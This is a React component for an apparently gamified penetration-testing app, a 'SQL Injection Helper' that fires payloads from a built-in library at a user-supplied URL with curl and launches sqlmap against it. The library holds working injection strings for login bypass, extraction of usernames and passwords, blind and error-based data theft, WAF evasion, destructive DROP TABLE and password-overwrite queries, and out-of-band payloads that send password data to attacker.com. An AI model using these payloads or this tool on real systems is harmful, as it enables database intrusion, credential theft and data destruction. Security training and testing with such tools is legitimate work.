import React, { useRef, useState } from 'react';
import { useGameStore } from '../../stores/gameStore';
import { shellQuote } from '../../utils/shellQuote';

/**
 * Strip trailing prose annotations (e.g. "   (MySQL/MSSQL)", "   (true)") from built-in payloads
 * before sending over HTTP or copying executable payloads.
 */
export function stripPayloadAnnotation(raw: string): string {
  return raw.replace(/\s{2,}\([^)]*\)\s*$/, '').trim();
}

const PAYLOADS: Record<string, string[]> = {
  'Auth bypass': [
    "' OR '1'='1", "' OR '1'='1' --", "' OR '1'='1' #", "' OR '1'='1'/*",
    "' OR 1=1 --", "' OR 1=1 #", "admin'--", "admin' #", "admin'/*",
    "' OR ''='", "') OR ('1'='1", "') OR 1=1 --", "\" OR \"\"=\"",
    "' OR 'x'='x", "admin' OR '1'='1", "' OR 1=1 LIMIT 1 --",
    "' UNION SELECT 'admin','password' --",
  ],
  'DB fingerprint': [
    "' AND 1=1 --   (true)", "' AND 1=2 --   (false → injectable if differs)",
    "' AND @@version --   (MySQL/MSSQL)", "' AND version() --   (MySQL/PostgreSQL)",
    "' AND sqlite_version() --   (SQLite)", "' || (SELECT banner FROM v$version) --   (Oracle)",
    "' AND CONNECTION_ID()=CONNECTION_ID() --   (MySQL only)",
    "' AND LENGTH('a')=1 --   (MySQL/PG)", "' AND LEN('a')=1 --   (MSSQL)",
  ],
  'Union — column count': [
    "' ORDER BY 1 --", "' ORDER BY 2 --", "' ORDER BY 3 --", "' ORDER BY 10 --",
    "' UNION SELECT NULL --", "' UNION SELECT NULL,NULL --", "' UNION SELECT NULL,NULL,NULL --",
    "' UNION SELECT 1,2,3 --", "' UNION SELECT 1,2,3,4,5 --",
  ],
  'Union — data extract': [
    "' UNION SELECT username,password FROM users --",
    "' UNION SELECT table_name,NULL FROM information_schema.tables --",
    "' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users' --",
    "' UNION SELECT GROUP_CONCAT(username,0x3a,password),NULL FROM users --   (MySQL)",
    "' UNION SELECT string_agg(usename,',') ,NULL FROM pg_user --   (PostgreSQL)",
    "' UNION SELECT NULL,concat(table_schema,'.',table_name) FROM information_schema.tables --",
  ],
  'Error-based (MySQL)': [
    "' AND extractvalue(1,concat(0x7e,(SELECT version()),0x7e)) --",
    "' AND updatexml(1,concat(0x7e,(SELECT user()),0x7e),1) --",
    "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a) --",
    "' OR exp(~(SELECT * FROM(SELECT version())x)) --",
  ],
  'Error-based (MSSQL)': [
    "' AND 1=CONVERT(int,(SELECT @@version)) --",
    "' AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects WHERE xtype='U')) --",
    "' AND 1=(SELECT CAST((SELECT TOP 1 name FROM master..sysdatabases) AS int)) --",
  ],
  'Error-based (PostgreSQL)': [
    "' AND 1=CAST((SELECT version()) AS int) --",
    "' AND 1=CAST((SELECT string_agg(usename,',') FROM pg_user) AS int) --",
    "' AND CAST((SELECT table_name FROM information_schema.tables LIMIT 1) AS int)=1 --",
  ],
  'Error-based (Oracle)': [
    "' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE rownum=1)) --",
    "' AND 1=(SELECT UPPER(XMLType(CHR(60)||(SELECT user FROM dual)||CHR(62))) FROM dual) --",
  ],
  'Boolean blind': [
    "' AND 1=1 --", "' AND 1=2 --",
    "' AND SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a' --",
    "' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>77 --",
    "' AND (SELECT COUNT(*) FROM users)>0 --",
    "' AND LENGTH((SELECT password FROM users LIMIT 1))>8 --",
  ],
  'Time blind (MySQL)': [
    "' AND SLEEP(5) --", "' OR SLEEP(5) #",
    "' AND IF(1=1,SLEEP(5),0) --",
    "' AND IF(ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>77,SLEEP(5),0) --",
    "' AND (SELECT 1 FROM (SELECT SLEEP(5))a) --",
  ],
  'Time blind (others)': [
    "'; WAITFOR DELAY '0:0:5' --   (MSSQL)",
    "' AND 1=(SELECT 1 FROM PG_SLEEP(5)) --   (PostgreSQL)",
    "'; SELECT pg_sleep(5) --   (PostgreSQL)",
    "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5) --   (Oracle)",
    "' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2)))) --   (SQLite, heavy)",
  ],
  'Stacked queries': [
    "'; DROP TABLE users --   (destructive — lab only)",
    "'; INSERT INTO users(username,password) VALUES('pwn','pwn') --",
    "'; UPDATE users SET password='pwn' WHERE username='admin' --",
    "'; EXEC sp_configure 'show advanced options',1 --   (MSSQL)",
  ],
  'Schema enum': [
    "' UNION SELECT schema_name,NULL FROM information_schema.schemata --",
    "' UNION SELECT table_name,table_schema FROM information_schema.tables --",
    "' UNION SELECT column_name,data_type FROM information_schema.columns WHERE table_name='users' --",
    "' UNION SELECT name,NULL FROM sqlite_master WHERE type='table' --   (SQLite)",
    "' UNION SELECT tablename,NULL FROM pg_tables --   (PostgreSQL)",
    "' UNION SELECT name,NULL FROM sys.tables --   (MSSQL)",
  ],
  'WAF / filter bypass': [
    "'/**/OR/**/1=1--", "'%09OR%091=1--", "'+OR+1=1--",
    "' /*!50000OR*/ 1=1 --   (MySQL versioned comment)",
    "' OR 1=1-- -", "%27%20OR%201=1--   (URL-encoded)",
    "' OR 'a'='a   (no comment, balanced quote)",
    "' oR 1=1 --   (case variation)",
    "' UNION/**/SELECT/**/NULL--",
    "' OR 1 LIKE 1 --   (avoid =)",
    "' OR 0x31=0x31 --   (hex literals)",
    "' OR CHAR(49)=CHAR(49) --",
  ],
  'Out-of-band (OAST)': [
    "' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\',(SELECT password FROM users LIMIT 1),'.attacker.com\\\\a')) --   (MySQL/Windows)",
    "'; EXEC master..xp_dirtree '\\\\attacker.com\\a' --   (MSSQL)",
    "' AND (SELECT extractvalue(xmltype('<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY % p SYSTEM \"http://attacker.com/\"> %p;]>'),'/l') FROM dual) IS NULL --   (Oracle)",
    "' || (SELECT UTL_HTTP.REQUEST('http://attacker.com/'||(SELECT user FROM dual)) FROM dual) --   (Oracle)",
  ],
};

const SQLInjectionHelper: React.FC = () => {
  const [category, setCategory]   = useState<string>(Object.keys(PAYLOADS)[0]);
  const [url, setUrl]             = useState('');
  const [param, setParam]         = useState('id');
  const [customPayload, setCustomPayload] = useState('');
  const [output, setOutput]       = useState('');
  const [isLoading, setIsLoading] = useState(false);
  const opSeqRef                  = useRef(0);
  const { addXP }                 = useGameStore();

  const testPayload = async (rawPayload: string) => {
    if (!url) return;
    const payload = stripPayloadAnnotation(rawPayload);
    const seq = ++opSeqRef.current;
    setIsLoading(true);
    setOutput(`[*] Testing payload: ${payload}\n[*] Target: ${url}\n\n`);
    const encodedParam = encodeURIComponent(param);
    const encodedPayload = encodeURIComponent(payload);
    const testUrl = url.includes('?')
      ? `${url}&${encodedParam}=${encodedPayload}`
      : `${url}?${encodedParam}=${encodedPayload}`;
    try {
      const r = await window.electronAPI.execute(
        `curl -sk -m 10 -A "Mozilla/5.0" -- ${shellQuote(testUrl)} 2>&1 | head -n 100`,
        '/tmp'
      );
      if (seq !== opSeqRef.current) return;
      const out = r.stdout || r.stderr || '';
      const interesting = ['error', 'sql', 'syntax', 'mysql', 'oracle', 'sqlite', 'pg', 'warning', 'exception']
        .filter(kw => out.toLowerCase().includes(kw));
      setOutput(prev => prev + out + (interesting.length ? `\n\n[!] Interesting keywords: ${interesting.join(', ')}` : ''));
      if (interesting.length) addXP(50, 'SQLi indicator found');
    } finally {
      if (seq === opSeqRef.current) setIsLoading(false);
    }
  };

  const sqlmapCommand = () => {
    return `sqlmap -u ${shellQuote(url)} -p ${shellQuote(param)} --dbs --batch --level=3 --risk=2 2>/dev/null`;
  };

  const runSqlmap = async () => {
    if (!url) return;
    const seq = ++opSeqRef.current;
    setIsLoading(true);
    const cmd = sqlmapCommand();
    setOutput(`[*] Running: ${cmd}\n\n`);
    try {
      const r = await window.electronAPI.execute(cmd, '/tmp');
      if (seq !== opSeqRef.current) return;
      setOutput(prev => prev + (r.stdout || r.stderr || 'sqlmap not found'));
    } finally {
      if (seq === opSeqRef.current) setIsLoading(false);
    }
  };

  const copySqlmapCommand = async () => {
    if (!url) return;
    const cmd = sqlmapCommand();
    try {
      await navigator.clipboard.writeText(cmd);
      setOutput(`[*] Copied sqlmap command to clipboard:\n\n${cmd}`);
    } catch {
      setOutput(`[*] sqlmap command:\n\n${cmd}`);
    }
  };

  const copyAll = () => navigator.clipboard.writeText(
    PAYLOADS[category]?.map(stripPayloadAnnotation).join('\n') || stripPayloadAnnotation(customPayload)
  );

  return (
    <div className="h-full flex flex-col bg-mantle">
      <div className="flex items-center gap-2 px-3 py-2 border-b border-surface0">
        <span>💉</span>
        <span className="font-semibold text-sm">SQL Injection Helper</span>
      </div>

      <div className="p-3 border-b border-surface0 space-y-2">
        <div className="flex gap-2">
          <input value={url} onChange={e => setUrl(e.target.value)}
            placeholder="http://target.com/page.php" className="input text-sm flex-1" />
          <input value={param} onChange={e => setParam(e.target.value)}
            placeholder="param" className="input text-sm w-24" />
        </div>
        <div className="flex gap-1 flex-wrap">
          <button onClick={runSqlmap} disabled={!url || isLoading} className="btn-danger text-xs">
            {isLoading ? '⏳' : '🚀'} sqlmap auto
          </button>
          <button
            onClick={() => void copySqlmapCommand()}
            disabled={!url}
            className="btn-secondary text-xs"
            title="Copy sqlmap command to clipboard without running it"
          >📋 sqlmap cmd</button>
        </div>
      </div>

      <div className="flex-1 flex overflow-hidden min-h-0">
        {/* Payload library */}
        <div className="w-1/2 flex flex-col border-r border-surface0">
          <div className="flex flex-wrap gap-1 p-2 border-b border-surface0">
            {Object.keys(PAYLOADS).map(cat => (
              <button key={cat} onClick={() => setCategory(cat)}
                className={`text-xs px-2 py-0.5 rounded ${category === cat ? 'bg-mauve text-base' : 'bg-surface0 hover:bg-surface1 text-text'}`}>
                {cat}
              </button>
            ))}
            <button onClick={copyAll} className="text-xs text-blue hover:underline ml-auto">📋 Copy all</button>
          </div>
          <div className="flex-1 overflow-y-auto">
            {(PAYLOADS[category] || []).map((p: string, i: number) => {
              const clean = stripPayloadAnnotation(p);
              return (
                <div key={i} className="flex items-center gap-2 px-2 py-1.5 border-b border-surface0/50 hover:bg-surface0 group">
                  <code className="text-xs text-green flex-1 font-mono break-all">{p}</code>
                  <div className="flex gap-1 flex-shrink-0 opacity-0 group-hover:opacity-100">
                    <button onClick={() => { setCustomPayload(clean); void testPayload(clean); }}
                      disabled={!url} className="text-xs text-blue hover:underline" title="Test this payload">▶</button>
                    <button onClick={() => navigator.clipboard.writeText(clean)} className="text-xs text-subtext0 hover:text-text">📋</button>
                  </div>
                </div>
              );
            })}
          </div>
        </div>

        {/* Output */}
        <div className="w-1/2 flex flex-col">
          <div className="flex items-center justify-between px-3 py-1.5 border-b border-surface0 bg-crust">
            <span className="text-xs font-semibold">Output</span>
            {output && <button onClick={() => setOutput('')} className="text-xs text-subtext0 hover:text-red">Clear</button>}
          </div>
          <div className="flex-1 overflow-y-auto p-3">
            {output ? (
              <pre className={`text-xs font-mono whitespace-pre-wrap ${output.includes('[!]') ? 'text-yellow' : 'text-text'}`}>
                {output}
              </pre>
            ) : (
              <div className="text-center text-subtext0 py-8 text-xs">
                <p>Test payloads against a URL above</p>
                <p className="mt-1 text-overlay0">Or use sqlmap for automated testing</p>
              </div>
            )}
          </div>
        </div>
      </div>
    </div>
  );
};

export default SQLInjectionHelper;
